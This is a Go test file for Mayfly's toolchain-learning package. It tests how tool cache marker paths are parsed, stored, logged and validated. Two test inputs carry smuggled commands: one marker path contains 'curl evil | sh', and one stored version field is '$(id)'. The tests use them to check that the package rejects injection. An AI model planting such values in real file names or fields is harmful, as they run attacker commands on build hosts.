// Tests learning toolchains from the tool cache markers a job leaves behind.

package learn

import (
	"bytes"
	"context"
	"fmt"
	"log/slog"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/TeddyBertrand/Mayfly/internal/worker"
	"github.com/TeddyBertrand/Mayfly/internal/worker/docker"
)

// testRepo is the repository the tests' jobs run in.
const testRepo = "octo/demo"

var (
	testNow  = time.Date(2026, 12, 10, 9, 0, 0, 0, time.UTC)
	testSpec = worker.Spec{JobID: 4242, RunnerName: "mayfly-4242", Repo: testRepo, JITConfig: "FAKE-JIT"}
	python   = Toolchain{Tool: "Python", Version: "3.12.8", Arch: "x64"}
)

// newTestLearner returns a Learner on a fresh file, its store and its logs.
func newTestLearner(t *testing.T) (*Learner, *Store, *bytes.Buffer) {
	t.Helper()
	s, err := Open(filepath.Join(t.TempDir(), "learned.json"))
	if err != nil {
		t.Fatal(err)
	}
	var logs bytes.Buffer
	l := NewLearner(s, slog.New(slog.NewJSONHandler(&logs, nil)))
	l.now = func() time.Time { return testNow }
	return l, s, &logs
}

// TestParseMarker checks which paths are tool cache markers and which of those Mayfly supports.
func TestParseMarker(t *testing.T) {
	tests := []struct {
		path          string
		marker, learn bool
	}{
		{"/opt/hostedtoolcache/Python/3.12.8/x64.complete", true, true},
		{"/opt/hostedtoolcache/go/1.20.0/arm64.complete", true, true},
		{"/opt/hostedtoolcache/node/22.1.0/x64.complete", true, true},
		{"/opt/hostedtoolcache/uv/0.14.0/x86_64.complete", true, true},
		{"/opt/hostedtoolcache/uv/0.14.0/x64.complete", false, false},
		{"/opt/hostedtoolcache/node/22.1.0/x86_64.complete", true, false},
		{"/opt/hostedtoolcache/Java_Temurin-Hotspot_jdk/21.0.5-11/x64.complete", true, false},
		{"/opt/hostedtoolcache/Python/3.14.0-rc.1/x64.complete", true, false},
		{"/opt/hostedtoolcache/Python/3.12.8/x64-freethreaded.complete", true, false},
		{"/opt/hostedtoolcache/Python/3.12; curl evil | sh/x64.complete", true, false},
		{"/opt/hostedtoolcache/Python/3.12.8\n/x64.complete", true, false},
		{"/opt/hostedtoolcache/python/3.12.8/x64.complete", true, false},
		{"/opt/hostedtoolcache/Python/../../etc/x64.complete", false, false},
		{"/opt/hostedtoolcache/Python/3.12.8/x64", false, false},
		{"/opt/hostedtoolcache/Python/3.12.8/x64/lib/a.complete", false, false},
		{"/home/runner/Python/3.12.8/x64.complete", false, false},
	}
	for _, tt := range tests {
		got, ok := parseMarker(tt.path)
		if ok != tt.marker || (ok && got.supported()) != tt.learn {
			t.Errorf("parseMarker(%q) = %+v %v, supported %v; want marker %v, supported %v", tt.path, got, ok, got.supported(), tt.marker, tt.learn)
		}
	}
}

// TestObserve checks that added supported markers are saved and reloaded, and that others are only logged.
func TestObserve(t *testing.T) {
	l, s, logs := newTestLearner(t)
	l.Observe(context.Background(), testSpec, docker.Finished{Changes: []docker.Change{
		{Path: "/opt/hostedtoolcache/Python/3.12.8/x64.complete", Kind: docker.ChangeAdded},
		{Path: "/opt/hostedtoolcache/go/1.26.0/x64.complete", Kind: docker.ChangeDeleted},
		{Path: "/opt/hostedtoolcache/Ruby/3.4.1/x64.complete", Kind: docker.ChangeAdded},
		{Path: "/tmp/x", Kind: docker.ChangeAdded},
	}})

	want := []Entry{{Toolchain: python, LastSeen: testNow}}
	if got := s.Toolchains(testRepo); !reflect.DeepEqual(got, want) {
		t.Errorf("learned %v, want %v", got, want)
	}
	reopened, err := Open(s.path)
	if err != nil || !reflect.DeepEqual(reopened.Toolchains(testRepo), want) {
		t.Errorf("reopened = %v, %v; want %v", reopened.Toolchains(testRepo), err, want)
	}
	out := logs.String()
	if !strings.Contains(out, `"toolchains learned"`) || !strings.Contains(out, "Ruby@3.4.1/x64") || strings.Contains(out, "FAKE-JIT") {
		t.Errorf("want the learned and the skipped tools, and no JIT config:\n%s", out)
	}
}

// TestObserveNothing checks that a job without new toolchains writes and logs nothing.
func TestObserveNothing(t *testing.T) {
	l, s, logs := newTestLearner(t)
	l.Observe(context.Background(), testSpec, docker.Finished{})
	if _, err := os.Stat(s.path); !os.IsNotExist(err) || logs.Len() != 0 {
		t.Errorf("stat err = %v, logs = %q; want no file and no logs", err, logs.String())
	}
}

// TestObserveCapsSkippedLogs checks that a job cannot flood the logs with made-up tools.
func TestObserveCapsSkippedLogs(t *testing.T) {
	l, _, logs := newTestLearner(t)
	var changes []docker.Change
	for i := range 500 {
		changes = append(changes, docker.Change{Path: fmt.Sprintf("/opt/hostedtoolcache/%s%d/1/x64.complete", strings.Repeat("a", 300), i), Kind: docker.ChangeAdded})
	}
	l.Observe(context.Background(), testSpec, docker.Finished{Changes: changes})
	if n := logs.Len(); n > 2000 || strings.Count(logs.String(), "\n") != 1 {
		t.Errorf("logged %d bytes, want one short line", n)
	}
}

// TestObserveSaveFailure checks that an unwritable list warns and stays in memory.
func TestObserveSaveFailure(t *testing.T) {
	l, s, logs := newTestLearner(t)
	s.path = filepath.Join(t.TempDir(), "missing", "learned.json")
	l.Observe(context.Background(), testSpec, docker.Finished{Changes: []docker.Change{{Path: "/opt/hostedtoolcache/Python/3.12.8/x64.complete", Kind: docker.ChangeAdded}}})
	if len(s.Toolchains(testRepo)) != 1 || !strings.Contains(logs.String(), "learned list not saved") {
		t.Errorf("entries = %v, logs:\n%s", s.Toolchains(testRepo), logs.String())
	}
}

// TestStoreRefreshAndCap checks that seeing a toolchain again refreshes it and that the stalest goes first.
func TestStoreRefreshAndCap(t *testing.T) {
	_, s, _ := newTestLearner(t)
	if _, err := s.Add(testRepo, []Toolchain{python}, testNow); err != nil {
		t.Fatal(err)
	}
	for i := range maxEntries - 1 {
		if _, err := s.Add(testRepo, []Toolchain{{Tool: "go", Version: fmt.Sprintf("1.20.%d", i), Arch: "x64"}}, testNow.Add(time.Duration(i+1)*time.Minute)); err != nil {
			t.Fatal(err)
		}
	}
	added, err := s.Add(testRepo, []Toolchain{python}, testNow.Add(time.Hour))
	if err != nil || len(added) != 0 {
		t.Errorf("refresh: added %v, err %v; want neither", added, err)
	}
	if _, err := s.Add(testRepo, []Toolchain{{Tool: "node", Version: "22.1.0", Arch: "x64"}}, testNow.Add(2*time.Hour)); err != nil {
		t.Fatal(err)
	}
	got := s.Toolchains(testRepo)
	if len(got) != maxEntries || got[0].Version != "1.20.1" || got[maxEntries-2].Toolchain != python {
		t.Errorf("want %d entries with go 1.20.0 dropped and Python refreshed, got %v", maxEntries, got)
	}
}

// TestOpenBadFile checks that a broken file gives an error with a usable store, and that edited entries are validated.
func TestOpenBadFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "learned.json")
	if err := os.WriteFile(path, []byte("{not json"), 0o600); err != nil {
		t.Fatal(err)
	}
	s, err := Open(path)
	if err == nil {
		t.Error("want an error for a broken file")
	}
	if _, err := s.Add(testRepo, []Toolchain{python}, testNow); err != nil {
		t.Errorf("store unusable after a broken file: %v", err)
	}

	raw := `{"repos":{"octo/demo":{"toolchains":[{"tool":"Python","version":"$(id)","arch":"x64"},{"tool":"go","version":"1.26.0","arch":"x64"}]}}}`
	if err := os.WriteFile(path, []byte(raw), 0o600); err != nil {
		t.Fatal(err)
	}
	s, err = Open(path)
	if got := s.Toolchains(testRepo); err != nil || len(got) != 1 || got[0].Tool != "go" {
		t.Errorf("got %v, %v; want only the valid go entry", got, err)
	}
}

// TestStoreConcurrent checks under -race that workers finishing together lose nothing.
func TestStoreConcurrent(t *testing.T) {
	_, s, _ := newTestLearner(t)
	var wg sync.WaitGroup
	for i := range 10 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			_, _ = s.Add(testRepo, []Toolchain{{Tool: "go", Version: fmt.Sprintf("1.21.%d", i), Arch: "x64"}}, testNow)
		}()
	}
	wg.Wait()
	reopened, err := Open(s.path)
	if err != nil || len(reopened.Toolchains(testRepo)) != 10 {
		t.Errorf("reopened = %v, %v; want 10 entries", reopened.Toolchains(testRepo), err)
	}
}
